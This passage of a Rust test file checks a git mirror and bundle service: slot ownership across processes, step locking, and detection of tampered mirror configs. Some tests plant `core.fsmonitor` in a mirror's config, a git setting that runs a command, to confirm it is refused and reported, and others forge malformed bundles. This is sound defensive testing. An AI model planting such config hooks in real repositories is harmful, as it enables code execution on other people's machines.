/// This test again, in a process of its own, in `role`, over `scene`.
fn d_process(scene: &FsPath, role: &str) -> Command {
    let mut cmd = Command::new(std::env::current_exe().unwrap());
    cmd.arg("--exact")
        .arg(std::thread::current().name().unwrap())
        .arg("--nocapture")
        .env_clear()
        .env(D_ROLE, role)
        .env(D_SCENE, scene)
        .env("PATH", std::env::var_os("PATH").unwrap_or_default())
        .env("HOME", scene)
        .env("TMPDIR", scene)
        .env("APP_DATA_DIR", scene.join("data"))
        .env("HORNHOOF_PRIVATE_DIR", scene.join("private"));
    cmd
}

/// A helper process, killed (SIGKILL) and reaped when dropped.
struct Helper(std::process::Child);

impl Helper {
    fn spawn(scene: &FsPath, role: &str) -> Self {
        Self(d_process(scene, role).spawn().unwrap())
    }

    fn kill(mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }

    /// Waits for the helper to end on its own; whether it passed.
    fn passed(mut self) -> bool {
        self.0.wait().unwrap().success()
    }
}

impl Drop for Helper {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

/// Waits (up to 30 s) until `name` stands in the scene.
fn wait_for(scene: &FsPath, name: &str) {
    let until = std::time::Instant::now() + std::time::Duration::from_secs(30);
    while !scene.join(name).exists() {
        assert!(std::time::Instant::now() < until, "{name} never came");
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
}

fn touch(scene: &FsPath, name: &str) {
    std::fs::write(scene.join(name), b"").unwrap();
}

/// One process's view of the scene: the copies through the grant `git`, the record, the task.
struct Shared {
    scene: std::path::PathBuf,
    place: Place,
    store: SliceStore,
    t: Target,
}

impl Shared {
    /// The lead (`fresh`) makes the department's remote and the task's copy first.
    fn of(scene: &FsPath, fresh: bool) -> Self {
        let remote = scene.join("remote.git");
        if fresh {
            sh(scene, &["init", "-q", "--bare", "remote.git"]);
            sh(scene, &["clone", "-q", remote.to_str().unwrap(), "other"]);
            let other = scene.join("other");
            sh(&other, &["symbolic-ref", "HEAD", "refs/heads/main"]);
            commit(&other, "README.md", "shop\n", "start");
            sh(&other, &["push", "-q", "origin", "main"]);
        }
        let root = super::super::resources().dir(GIT_DIR).unwrap();
        let place = Place::open(root, Transports::HttpsAndLocal);
        let t = Target {
            task_id: "t1".into(),
            department_id: "dept-1".into(),
            repository_id: "repo-1".into(),
            url: remote.to_string_lossy().into_owned(),
            base: "main".into(),
            folder: "shop".into(),
        };
        let data_dir = scene.join("store");
        std::fs::create_dir_all(&data_dir).unwrap();
        let store = Store::new(data_dir, DEFAULT_QUOTA_BYTES)
            .for_slice(SLICE_ID)
            .unwrap();
        if fresh {
            place.prepare(&t).unwrap();
            let mut data = Copies::default();
            data.copies.insert("t1".into(), entry(&t));
            assert!(save(&store, &mut data).is_ok());
        }
        Self {
            scene: scene.to_path_buf(),
            place,
            store,
            t,
        }
    }

    fn open_slot(&self, session: &str) -> Result<Lent, OperationError> {
        open_kept_slot_in(&self.store, &self.place, &owner(), &d_input(session))
    }

    fn export(&self, nonce: u8) -> Result<Lent, OperationError> {
        let input = json!({ "taskId": "t1", "agentId": "mira" });
        export_bundle_in(
            &self.store,
            &self.place,
            &ready_turn(),
            &owner(),
            &input,
            &hex32(nonce),
        )
    }

    fn passed(&self) {
        touch(&self.scene, "passed");
    }
}

/// T1 (F65): a slot is held by the live process that opened it, not by its age. While its writer lives,
/// the session's slot is `busy`, even past an hour (a slow stdin is no abandoned slot); once the writer is
/// gone (SIGKILL), the slot opens at once, empty: what the dead writer left goes.
#[test]
fn a_live_writer_holds_its_slot_and_a_dead_writers_slot_opens_at_once() {
    let Some((role, scene)) = d_role() else {
        return;
    };
    let s1 = hex32(1);
    if role == "hold-slot" {
        let p = Shared::of(&scene, false);
        let slot = p.open_slot(&s1).unwrap();
        std::fs::write(slot.path().join("task-t1.bundle"), b"half").unwrap();
        touch(&scene, "ready");
        std::thread::sleep(std::time::Duration::from_secs(60));
        return;
    }
    let p = Shared::of(&scene, true);
    let writer = Helper::spawn(&scene, "hold-slot");
    wait_for(&scene, "ready");
    assert_eq!(
        p.open_slot(&s1).err(),
        Some(OperationError::Invalid("busy"))
    );
    // Its mark an hour and more old: the writer lives, so the slot is still its own.
    let mark = p
        .place
        .root()
        .join("incoming/t1")
        .join(format!("{s1}.open"));
    let old = std::time::SystemTime::now() - std::time::Duration::from_secs(2 * 60 * 60);
    std::fs::File::options()
        .write(true)
        .open(&mark)
        .unwrap()
        .set_modified(old)
        .unwrap();
    assert_eq!(
        p.open_slot(&s1).err(),
        Some(OperationError::Invalid("busy")),
        "a live writer's slot was taken for its age"
    );
    writer.kill();
    let fresh = p.open_slot(&s1).unwrap();
    assert_eq!(files_under(fresh.path()), Vec::<std::path::PathBuf>::new());
    p.passed();
}

/// T3 (F65): two exports of one task at once are both read whole: an export removes only what no live
/// process holds, so the second never takes the first's bundle away before it is read.
#[test]
fn two_exports_of_a_task_at_once_are_both_read_whole() {
    let Some((role, scene)) = d_role() else {
        return;
    };
    if role == "export-read" {
        let p = Shared::of(&scene, false);
        let lent = p.export(1).unwrap();
        touch(&scene, "ready");
        wait_for(&scene, "go");
        let bytes = std::fs::read(lent.path().join("task-t1.bundle"))
            .expect("the first export, read after the second began");
        std::fs::write(scene.join("first.bundle"), bytes).unwrap();
        touch(&scene, "read");
        return;
    }
    let p = Shared::of(&scene, true);
    let head = sh(
        &p.place.root().join("mirrors/dept-1/shop.git"),
        &["rev-parse", "refs/heads/task-t1"],
    );
    let first = Helper::spawn(&scene, "export-read");
    wait_for(&scene, "ready");
    let second = p.export(2).unwrap();
    let mine = second.path().join("task-t1.bundle");
    let heads = sh(
        &scene.join("other"),
        &["bundle", "list-heads", mine.to_str().unwrap()],
    );
    assert_eq!(heads.trim(), format!("{head} refs/heads/task-t1"));
    touch(&scene, "go");
    assert!(first.passed(), "the first export was taken away");
    let theirs = scene.join("first.bundle");
    let heads = sh(
        &scene.join("other"),
        &["bundle", "list-heads", theirs.to_str().unwrap()],
    );
    assert_eq!(heads.trim(), format!("{head} refs/heads/task-t1"));
    p.passed();
}

/// T4 (F65): every step that writes the mirror, the quarantine or the record takes the step's lock between
/// processes (`step.lock` in the grant `git`, flock) before its own Mutex: while another process holds it,
/// a kept bundle's keeping and taking, a hand-in and a turn's end all wait, and go on once it is let go.
#[test]
fn every_step_waits_for_the_step_lock_another_process_holds() {
    let Some((role, scene)) = d_role() else {
        return;
    };
    if role == "hold-step" {
        let p = Shared::of(&scene, false);
        let lock = std::fs::File::options()
            .read(true)
            .write(true)
            .create(true)
            .truncate(false)
            .open(p.place.root().join("step.lock"))
            .unwrap();
        lock.lock().unwrap();
        touch(&scene, "ready");
        wait_for(&scene, "release");
        drop(lock);
        return;
    }
    let p = Shared::of(&scene, true);
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let turn = ready_turn();
    // Before the lock is held: a session's bundle in its slot, the same work kept for another session and
    // handed in by the work turn, and a turn's mark.
    let copy = p.place.root().join("copies/t1");
    let head = commit(&copy, "a.txt", "work\n", "Work");
    let work = scene.join("work.bundle");
    bundle_of(&copy, &work, &["task-t1"]);
    let bytes = std::fs::read(&work).unwrap();
    let (s1, s2) = (hex32(1), hex32(2));
    let slot = p.open_slot(&s2).unwrap();
    std::fs::write(slot.path().join("task-t1.bundle"), &bytes).unwrap();
    keep_session_in(&p.store, &p.place, &owner(), &d_input(&s2)).unwrap();
    let slot = p.open_slot(&s1).unwrap();
    std::fs::write(slot.path().join("task-t1.bundle"), &bytes).unwrap();
    let outbox = open_outbox_in(&p.store, &p.place, &turn, &mira, "t1").unwrap();
    std::fs::write(outbox.path().join("task-t1.bundle"), &bytes).unwrap();
    let token = "a".repeat(32);
    drop(open_turn_in(&p.store, &p.place, &turn, &mira, "t1", &token, 5).unwrap());

    let holder = Helper::spawn(&scene, "hold-step");
    wait_for(&scene, "ready");
    let given = |_: &Principal, _: &str| -> Result<Target, Refusal> { Ok(p.t.clone()) };
    let kept = json!({ "taskId": "t1", "sessionId": s2, "commit": head, "agentId": "mira" });
    let results = std::thread::scope(|scope| {
        let steps = vec![
            (
                "keep_session",
                scope.spawn(|| keep_session_in(&p.store, &p.place, &owner(), &d_input(&s1))),
            ),
            (
                "accept_kept",
                scope.spawn(|| accept_kept_in(&p.store, &p.place, &given, &turn, &owner(), &kept)),
            ),
            (
                "accept_work",
                scope.spawn(|| {
                    accept_work_in(&p.store, &p.place, &given, &turn, &mira, &work_turn(&head))
                }),
            ),
            (
                "end_turn",
                scope.spawn(|| end_turn_in(&p.store, &p.place, &mira, "t1", Some(token.as_str()))),
            ),
        ];
        std::thread::sleep(std::time::Duration::from_millis(800));
        let early: Vec<&str> = steps
            .iter()
            .filter(|(_, step)| step.is_finished())
            .map(|(name, _)| *name)
            .collect();
        touch(&scene, "release");
        let done: Vec<(&str, Result<Value, OperationError>)> = steps
            .into_iter()
            .map(|(name, step)| (name, step.join().unwrap()))
            .collect();
        (early, done)
    });
    assert!(holder.passed());
    let (early, done) = results;
    assert_eq!(
        early,
        Vec::<&str>::new(),
        "went on under another process's step lock"
    );
    for (name, result) in done {
        assert!(result.is_ok(), "{name}: {result:?}");
    }
    assert!(!p.place.root().join("quarantine/t1").exists());
    assert_eq!(d_mirror_head(&p), head);
    p.passed();
}

fn d_mirror_head(p: &Shared) -> String {
    sh(
        &p.place.root().join("mirrors/dept-1/shop.git"),
        &["rev-parse", "refs/heads/task-t1"],
    )
}

/// T2 (F65): a keep that ended without a bundle (providers' bad tar: exit 4 with no keep_session, or a
/// keep_session that found none) never leaves the session's slot busy: in the same process the slot opens
/// again at once after keep_session's `no_bundle`, and after a writer process that ended, it opens at once,
/// empty.
#[test]
fn a_slot_whose_keep_failed_or_whose_writer_ended_opens_again_at_once() {
    let Some((role, scene)) = d_role() else {
        return;
    };
    let (s1, s2) = (hex32(1), hex32(2));
    if role == "write-and-end" {
        let p = Shared::of(&scene, false);
        let slot = p.open_slot(&s2).unwrap();
        std::fs::write(slot.path().join("task-t1.bundle"), b"half a tar").unwrap();
        return;
    }
    let p = Shared::of(&scene, true);
    drop(p.open_slot(&s1).unwrap());
    assert_eq!(
        keep_session_in(&p.store, &p.place, &owner(), &d_input(&s1)),
        Err(OperationError::Invalid("no_bundle"))
    );
    assert!(
        p.open_slot(&s1).is_ok(),
        "a keep with no bundle left its slot busy"
    );

    assert!(Helper::spawn(&scene, "write-and-end").passed());
    let fresh = p.open_slot(&s2).expect("an ended writer's slot left busy");
    assert_eq!(files_under(fresh.path()), Vec::<std::path::PathBuf>::new());
    p.passed();
}

impl Shared {
    /// The slice's REST steps over this scene, as the server process runs them (the owner's).
    fn routes(&self) -> axum::Router {
        let data = self.scene.join("store");
        let place = self.place.clone();
        let t = self.t.clone();
        let deps = Deps {
            store: Arc::new(move || {
                Store::new(data.clone(), DEFAULT_QUOTA_BYTES).for_slice(SLICE_ID)
            }),
            place: Arc::new(move || -> Result<Place, Refusal> { Ok(place.clone()) }),
            resolve: Arc::new(
                move |_: &Principal, task: &str| -> Result<Target, Refusal> {
                    Ok(Target {
                        task_id: task.into(),
                        ..t.clone()
                    })
                },
            ),
            clock: Arc::new(|| 1_700_000_000_000u64),
            review: Arc::new(|_: &Principal, _: &Value| json!({ "outcome": "none" })),
            told: Arc::new(|_: &Principal, _: &Value| json!({ "outcome": "written" })),
            confirmed: Arc::new(|_: &Entry| false),
            board: Arc::new(|| None),
            rules: Arc::new(|_: &Principal, _: &Target| None),
            crew: Arc::new(local_crew),
        };
        routes(deps)
    }

    /// The owner's REST `prepare` of `task`, as the server runs it; its status and its body (what a refusal says).
    fn prepare(&self, task: &str) -> (StatusCode, String) {
        let app = self.routes();
        let mut req = Request::builder()
            .method(Method::POST)
            .uri(format!("/{task}/prepare"))
            .body(Body::empty())
            .unwrap();
        req.extensions_mut().insert(access(true, false));
        tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap()
            .block_on(async move {
                let answer = app.oneshot(req).await.unwrap();
                let status = answer.status();
                let body = to_bytes(answer.into_body(), usize::MAX).await.unwrap();
                (status, String::from_utf8_lossy(&body).into_owned())
            })
    }
}

/// T4 (F65, the whole table): every operation that goes through the record's step, and the server's REST
/// step (`prepare`), waits while another process holds `step.lock`, and goes on once it is let go:
/// open_copy, open_kept_slot, keep_session, export_bundle, accept_kept, accept_work,
/// end_turn, prepare.
#[test]
fn every_operation_through_the_record_waits_for_the_step_lock_another_process_holds() {
    let Some((role, scene)) = d_role() else {
        return;
    };
    if role == "hold-step" {
        let p = Shared::of(&scene, false);
        let lock = std::fs::File::options()
            .read(true)
            .write(true)
            .create(true)
            .truncate(false)
            .open(p.place.root().join("step.lock"))
            .unwrap();
        lock.lock().unwrap();
        touch(&scene, "ready");
        wait_for(&scene, "release");
        drop(lock);
        return;
    }
    let p = Shared::of(&scene, true);
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let turn = ready_turn();
    let copy = p.place.root().join("copies/t1");
    let head = commit(&copy, "a.txt", "work\n", "Work");
    let work = scene.join("work.bundle");
    bundle_of(&copy, &work, &["task-t1"]);
    let bytes = std::fs::read(&work).unwrap();
    let (s1, s2, s3) = (hex32(1), hex32(2), hex32(3));
    {
        let slot = p.open_slot(&s2).unwrap();
        std::fs::write(slot.path().join("task-t1.bundle"), &bytes).unwrap();
        keep_session_in(&p.store, &p.place, &owner(), &d_input(&s2)).unwrap();
    }
    let slot = p.open_slot(&s1).unwrap();
    std::fs::write(slot.path().join("task-t1.bundle"), &bytes).unwrap();
    let outbox = open_outbox_in(&p.store, &p.place, &turn, &mira, "t1").unwrap();
    std::fs::write(outbox.path().join("task-t1.bundle"), &bytes).unwrap();
    let (a, b) = ("a".repeat(32), "b".repeat(32));
    drop(open_turn_in(&p.store, &p.place, &turn, &mira, "t1", &a, 5).unwrap());

    let holder = Helper::spawn(&scene, "hold-step");
    wait_for(&scene, "ready");
    let given = |_: &Principal, _: &str| -> Result<Target, Refusal> { Ok(p.t.clone()) };
    let kept = json!({ "taskId": "t1", "sessionId": s2, "commit": head, "agentId": "mira" });
    let ok = |r: Result<Value, OperationError>| r.map(drop).map_err(|e| format!("{e:?}"));
    let lent = |r: Result<Lent, OperationError>| r.map(drop).map_err(|e| format!("{e:?}"));
    type Step<'a> = Box<dyn FnOnce() -> Result<(), String> + Send + 'a>;
    let table: Vec<(&str, Step)> = vec![
        (
            "open_copy",
            Box::new(|| lent(open_turn_in(&p.store, &p.place, &turn, &mira, "t1", &b, 6))),
        ),
        ("open_kept_slot", Box::new(|| lent(p.open_slot(&s3)))),
        (
            "keep_session",
            Box::new(|| ok(keep_session_in(&p.store, &p.place, &owner(), &d_input(&s1)))),
        ),
        ("export_bundle", Box::new(|| lent(p.export(9)))),
        (
            "accept_kept",
            Box::new(|| {
                ok(accept_kept_in(
                    &p.store,
                    &p.place,
                    &given,
                    &turn,
                    &owner(),
                    &kept,
                ))
            }),
        ),
        (
            "accept_work",
            Box::new(|| {
                ok(accept_work_in(
                    &p.store,
                    &p.place,
                    &given,
                    &turn,
                    &mira,
                    &work_turn(&head),
                ))
            }),
        ),
        (
            "end_turn",
            Box::new(|| {
                ok(end_turn_in(
                    &p.store,
                    &p.place,
                    &mira,
                    "t1",
                    Some(a.as_str()),
                ))
            }),
        ),
        (
            "prepare",
            Box::new(|| {
                let (status, body) = p.prepare("t1");
                if status.is_success() {
                    Ok(())
                } else {
                    Err(format!("{status} {body}"))
                }
            }),
        ),
    ];
    let (early, done) = std::thread::scope(|scope| {
        let steps: Vec<_> = table
            .into_iter()
            .map(|(name, step)| (name, scope.spawn(step)))
            .collect();
        std::thread::sleep(std::time::Duration::from_millis(800));
        let early: Vec<&str> = steps
            .iter()
            .filter(|(_, step)| step.is_finished())
            .map(|(name, _)| *name)
            .collect();
        touch(&scene, "release");
        let done: Vec<(&str, Result<(), String>)> = steps
            .into_iter()
            .map(|(name, step)| (name, step.join().unwrap()))
            .collect();
        (early, done)
    });
    assert!(holder.passed());
    assert_eq!(
        early,
        Vec::<&str>::new(),
        "went on under another process's step lock"
    );
    for (name, result) in done {
        assert_eq!(result, Ok(()), "{name}");
    }
    p.passed();
}

/// T4 (F65): two processes writing the record at once (the server's REST prepare here and there) lose
/// nothing: every task either prepared is in the record after both.
#[test]
fn two_processes_writing_the_record_at_once_lose_nothing() {
    let Some((role, scene)) = d_role() else {
        return;
    };
    let tasks = |ids: &[&str], p: &Shared| {
        for id in ids {
            let (status, body) = p.prepare(id);
            assert!(status.is_success(), "{id}: {status} {body}");
        }
    };
    if role == "prepare-there" {
        let p = Shared::of(&scene, false);
        wait_for(&scene, "go");
        tasks(&["t2", "t3", "t4"], &p);
        return;
    }
    let p = Shared::of(&scene, true);
    let there = Helper::spawn(&scene, "prepare-there");
    touch(&scene, "go");
    tasks(&["t5", "t6", "t7"], &p);
    assert!(there.passed());
    let data = load(&p.store).ok().unwrap();
    let recorded: Vec<&str> = data.copies.keys().map(String::as_str).collect();
    assert_eq!(recorded, ["t1", "t2", "t3", "t4", "t5", "t6", "t7"]);
    p.passed();
}

// ── F65: the mirror's seal and alarm are written only inside the step (under step.lock) ──────────────
// Outside a step (path_of, head, review_packet, a review of the head) the mirror's config is only looked
// at: a config that is not plain is refused (unsafe_path) with no alarm written; a plain one is worked
// with, with no seal written. So no flock is ever taken twice in a step, review_packet never waits (W1),
// and a reader during another's step never writes a false alarm.

fn notes(d: &Desk) -> (std::path::PathBuf, std::path::PathBuf) {
    let at = d.w.place.root().join("mirrors/dept-1");
    (
        at.join("shop.git.config-sha256"),
        at.join("shop.git.config-changed"),
    )
}

fn mirror_head(d: &Desk) -> String {
    d.w.mirror_ref("refs/heads/task-t1")
}

/// A mirror without a seal (an earlier version's), plain: outside a step it is worked with and no seal is
/// written; the next step writes it.
#[test]
fn outside_a_step_a_plain_mirror_is_worked_with_and_only_the_next_step_seals_it() {
    let d = desk("d-seal-plain");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let (seal, alarm) = notes(&d);
    std::fs::remove_file(&seal).unwrap();
    let head = mirror_head(&d);
    assert_eq!(
        d.w.place.status(&d.t).map(|s| s.head).ok(),
        Some(head.clone())
    );
    assert!(!seal.exists(), "a seal written outside a step");
    assert!(!alarm.exists());
    // The next step: the executor's turn opening in the copy (open_copy, through the record's step).
    let lent = open_turn_in(
        &d.store,
        &d.w.place,
        &ready_turn(),
        &mira,
        "t1",
        &"a".repeat(32),
        5,
    );
    assert!(lent.is_ok(), "{:?}", lent.err());
    assert!(seal.exists(), "the step did not seal the mirror");
    assert!(!alarm.exists());
}

/// Another's step: step.lock held by another thread of this process while `f` runs (flock is the open
/// file's: a try of the lock from here finds it held), let go after.
fn during_anothers_step(place: &Place, f: impl FnOnce()) {
    let place = place.clone();
    let (held, is_held) = std::sync::mpsc::channel::<()>();
    let (end, ended) = std::sync::mpsc::channel::<()>();
    std::thread::scope(move |s| {
        s.spawn(move || {
            let _step = place.step_lock().unwrap();
            held.send(()).unwrap();
            let _ = ended.recv();
        });
        is_held.recv().unwrap();
        f();
        drop(end);
    });
}

/// A mirror without a seal whose config is not plain, read while another's step runs: refused with no
/// alarm (the step may be the one changing it); the next step refuses it and writes the alarm.
#[test]
fn a_mirror_not_plain_read_during_anothers_step_is_refused_and_a_step_writes_the_alarm() {
    let d = desk("d-alarm-step");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let (seal, alarm) = notes(&d);
    std::fs::remove_file(&seal).unwrap();
    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    sh(&mirror, &["config", "core.fsmonitor", "/bin/true"]);
    during_anothers_step(&d.w.place, || {
        let refused = d.w.place.status(&d.t).err().map(|r| r.code);
        assert_eq!(refused, Some("unsafe_path"));
        assert!(
            !alarm.exists(),
            "an alarm written while another's step runs"
        );
        assert!(!seal.exists());
    });
    let opened = open_turn_in(
        &d.store,
        &d.w.place,
        &ready_turn(),
        &mira,
        "t1",
        &"a".repeat(32),
        5,
    );
    assert_eq!(opened.err(), Some(OperationError::Invalid("unsafe_path")));
    assert!(alarm.exists(), "the step did not write the alarm");
}

/// A reader outside the step while another's step changes the mirror's config (prepare's `remote add`
/// between its two seals) sees a config that is not the sealed one: it is refused, and writes no alarm, so
/// the step's own change never locks the repository up. Once the step is through, reading goes on.
#[test]
fn a_reader_during_anothers_step_writes_no_false_alarm() {
    let d = desk("d-alarm-reader");
    let (seal, alarm) = notes(&d);
    assert!(seal.exists());
    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    let config = std::fs::read(mirror.join("config")).unwrap();
    during_anothers_step(&d.w.place, || {
        // The step's own write, half way: the config no longer the one sealed.
        sh(
            &mirror,
            &[
                "config",
                "remote.origin.fetch",
                "+refs/heads/*:refs/heads/*",
            ],
        );
        let refused = d.w.place.status(&d.t).err().map(|r| r.code);
        assert_eq!(refused, Some("unsafe_path"));
        assert!(!alarm.exists(), "a false alarm written by a reader");
        // The step through: its config again the one sealed.
        std::fs::write(mirror.join("config"), &config).unwrap();
    });
    assert!(d.w.place.status(&d.t).is_ok());
    assert!(!alarm.exists());
}

/// G1b outside a step (Mac, F65): a sealed mirror's config changed while no step runs is no step's own: the
/// reader that finds it (path_of, head, open_outbox, review: what the CLI in a copy reaches) takes the step
/// itself, without waiting, and tells the owner; putting the config back does not lift it.
#[test]
fn a_config_changed_while_no_step_runs_is_told_by_its_reader_and_putting_it_back_does_not_lift_it()
{
    let d = desk("d-alarm-nostep");
    let (seal, alarm) = notes(&d);
    assert!(seal.exists());
    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    let config = std::fs::read(mirror.join("config")).unwrap();
    sh(&mirror, &["config", "core.fsmonitor", "/bin/true"]);
    assert_eq!(
        d.w.place.status(&d.t).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert!(alarm.exists(), "the owner is not told");
    std::fs::write(mirror.join("config"), &config).unwrap();
    assert_eq!(
        d.w.place.status(&d.t).err().map(|r| r.code),
        Some("unsafe_path"),
        "putting the config back lifted it"
    );
}

/// The same for a mirror without a seal (an earlier version's) whose config is not plain: read while no step
/// runs, the reader takes the step and tells the owner.
#[test]
fn a_mirror_not_plain_read_while_no_step_runs_is_told_by_its_reader() {
    let d = desk("d-alarm-nostep-old");
    let (seal, alarm) = notes(&d);
    std::fs::remove_file(&seal).unwrap();
    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    let config = std::fs::read(mirror.join("config")).unwrap();
    sh(&mirror, &["config", "core.fsmonitor", "/bin/true"]);
    assert_eq!(
        d.w.place.status(&d.t).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert!(alarm.exists(), "the owner is not told");
    assert!(!seal.exists());
    std::fs::write(mirror.join("config"), &config).unwrap();
    assert_eq!(
        d.w.place.status(&d.t).err().map(|r| r.code),
        Some("unsafe_path"),
        "putting the config back lifted it"
    );
}

/// A step through between the reader's look and its try of step.lock (its config sealed again, put here
/// through the seam between the two): the reader, looking again inside the step it took, finds the config
/// as kept: no alarm, and reading goes on.
#[test]
fn a_step_through_between_the_readers_look_and_its_lock_is_no_alarm() {
    let d = desk("d-alarm-between");
    let (seal, alarm) = notes(&d);
    assert!(seal.exists());
    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    let config = std::fs::read(mirror.join("config")).unwrap();
    sh(
        &mirror,
        &[
            "config",
            "remote.origin.fetch",
            "+refs/heads/*:refs/heads/*",
        ],
    );
    let put_back = mirror.join("config");
    d.w.place
        .before_trying_step(move || std::fs::write(put_back, config).unwrap());
    let read = d.w.place.status(&d.t);
    assert!(read.is_ok(), "{:?}", read.err());
    assert!(!alarm.exists(), "a false alarm after the step was through");
}

/// A mirror without a seal a reader outside a step worked with (this process remembers its config as it
/// was then), whose config is then changed outside the server (here to another config that is still plain):
/// the next reader outside a step takes a step (none runs), finds it not the remembered one and tells the
/// owner; putting the config back does not lift it, and no seal is written.
#[test]
fn a_mirror_without_a_seal_changed_after_a_reader_took_it_is_told() {
    let d = desk("d-unsealed-moved");
    let (seal, alarm) = notes(&d);
    std::fs::remove_file(&seal).unwrap();
    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    let config = std::fs::read(mirror.join("config")).unwrap();
    assert!(d.w.place.status(&d.t).is_ok());
    assert!(!seal.exists() && !alarm.exists());
    sh(&mirror, &["config", "core.filemode", "false"]);
    assert_ne!(std::fs::read(mirror.join("config")).unwrap(), config);
    assert_eq!(
        d.w.place.status(&d.t).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert!(alarm.exists(), "the owner is not told");
    assert!(!seal.exists(), "a changed config was sealed");
    std::fs::write(mirror.join("config"), &config).unwrap();
    assert_eq!(
        d.w.place.status(&d.t).err().map(|r| r.code),
        Some("unsafe_path"),
        "putting the config back lifted it"
    );
}

/// The same mirror whose config did not change: every reader outside a step goes on with no alarm, and the
/// next step seals it.
#[test]
fn a_mirror_without_a_seal_unchanged_after_a_reader_took_it_is_sealed_by_the_next_step() {
    let d = desk("d-unsealed-kept");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let (seal, alarm) = notes(&d);
    std::fs::remove_file(&seal).unwrap();
    assert!(d.w.place.status(&d.t).is_ok());
    assert!(d.w.place.status(&d.t).is_ok());
    assert!(!seal.exists() && !alarm.exists());
    let opened = open_turn_in(
        &d.store,
        &d.w.place,
        &ready_turn(),
        &mira,
        "t1",
        &"a".repeat(32),
        5,
    );
    assert!(opened.is_ok(), "{:?}", opened.err());
    assert!(seal.exists(), "the step did not seal the mirror");
    assert!(!alarm.exists());
    assert!(d.w.place.status(&d.t).is_ok());
}

/// A step's own write is never taken for a change: a mirror a reader took outside a step (remembered with
/// its config then) and then removed by the owner is made anew by the next prepare (its own `init` and
/// `remote add`, inside its step): sealed, no alarm.
#[test]
fn prepare_over_a_mirror_a_reader_took_seals_it_with_no_alarm() {
    let d = desk("d-unsealed-prepare");
    let (seal, alarm) = notes(&d);
    std::fs::remove_file(&seal).unwrap();
    assert!(d.w.place.status(&d.t).is_ok());
    assert!(!seal.exists() && !alarm.exists());
    std::fs::remove_dir_all(d.w.place.root().join("mirrors/dept-1/shop.git")).unwrap();
    std::fs::remove_dir_all(d.w.place.root().join("copies/t1")).unwrap();
    let _step = d.w.place.step_lock().unwrap();
    let prepared = d.w.place.prepare(&d.t);
    assert!(prepared.is_ok(), "{:?}", prepared.err());
    assert!(seal.exists(), "the step did not seal the mirror it made");
    assert!(!alarm.exists(), "the step's own write taken for a change");
}

/// UN1′ (F65): `git init --bare` writes its config key by key (a lock and a rename each), so a reader
/// outside the step may remember a plain part of it (P0′ ≠ P0) while `init` runs. The step that made the
/// mirror takes it as `init` left it: sealed, no alarm. Here the reader's memory is put right after `init`
/// (a fingerprint other than P0).
#[test]
fn a_reader_that_remembered_init_half_way_raises_no_alarm_on_the_new_mirror() {
    let d = desk("d-un1-half");
    let (seal, alarm) = notes(&d);
    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    std::fs::remove_dir_all(&mirror).unwrap();
    std::fs::remove_file(&seal).unwrap();
    std::fs::remove_dir_all(d.w.place.root().join("copies/t1")).unwrap();
    let place = d.w.place.clone();
    d.w.place.at_seam("after_init", move || {
        place.remember_unsealed(FsPath::new("mirrors/dept-1/shop.git"), &"0".repeat(64));
    });
    let _step = d.w.place.step_lock().unwrap();
    let prepared = d.w.place.prepare(&d.t);
    assert!(prepared.is_ok(), "{:?}", prepared.err());
    assert!(seal.exists(), "the new mirror was not sealed");
    assert!(!alarm.exists(), "a false alarm on the new mirror");
}

/// The lane hands in what the mirror does not have: a bundle that begins at the mirror's head is taken.
#[test]
fn a_bundle_from_the_mirrors_head_on_is_taken() {
    let d = desk("d-incremental");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let first = d.bundle_work(&mira, "a.txt");
    d.accept(&mira, work_turn(&first)).unwrap();
    let copy = d.w.place.root().join("copies/t1");
    for head in [first.clone(), commit(&copy, "b.txt", "more\n", "More")] {
        let outbox = open_outbox_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1").unwrap();
        bundle_of(
            &copy,
            &outbox.path().join("task-t1.bundle"),
            &["task-t1", &format!("^{first}^@")],
        );
        assert!(d.accept(&mira, work_turn(&head)).is_ok());
    }
    assert_eq!(d.w.place.status(&d.t).unwrap().ahead, 2);
}

// ── KB1 (F65): keep checks a session's bundle as accept does ───────────────────────────────────────
// The writer of a slot (the agent's processes, the same uid) lives on after its entry renames the bundle
// and ends, and may rewrite it; so keep runs check B, the one function accept runs (a quarantine reading
// the mirror's objects, one value of the task's branch, no loose objects, `index-pack --strict`, its head a
// commit, its history whole), on a copy of its own, and keeps that copy; there is no commit to compare.

/// KB1: a bundle of another branch, one naming the task's branch twice, one with a broken object, one
/// whose base is not in the mirror, or one whose history does not start from the base is `invalid_bundle`: the slot is closed, and what is kept stays as it
/// was. A right bundle is kept as before.
#[test]
fn keep_checks_a_bundle_as_accept_does_before_it_is_kept() {
    let d = desk("d-keep-checked");
    let good = d.work_bundle(1);
    d.kept(&hex32(9), &good);
    let kept_before = d.kept_of();
    let work = d.w.dir.join("session-work");
    let head = sh(&work, &["rev-parse", "HEAD"]);
    let base = d.w.remote_main();
    // Another branch only.
    sh(&work, &["branch", "task-t2", &head]);
    bundle_of(&work, &d.w.dir.join("foreign.bundle"), &["task-t2"]);
    let foreign = std::fs::read(d.w.dir.join("foreign.bundle")).unwrap();
    // The task's branch named twice.
    let line = format!("{head} refs/heads/task-t1\n");
    let at = good
        .windows(line.len())
        .position(|w| w == line.as_bytes())
        .unwrap();
    let mut twice = good[..at].to_vec();
    twice.extend_from_slice(format!("{base} refs/heads/task-t1\n").as_bytes());
    twice.extend_from_slice(&good[at..]);
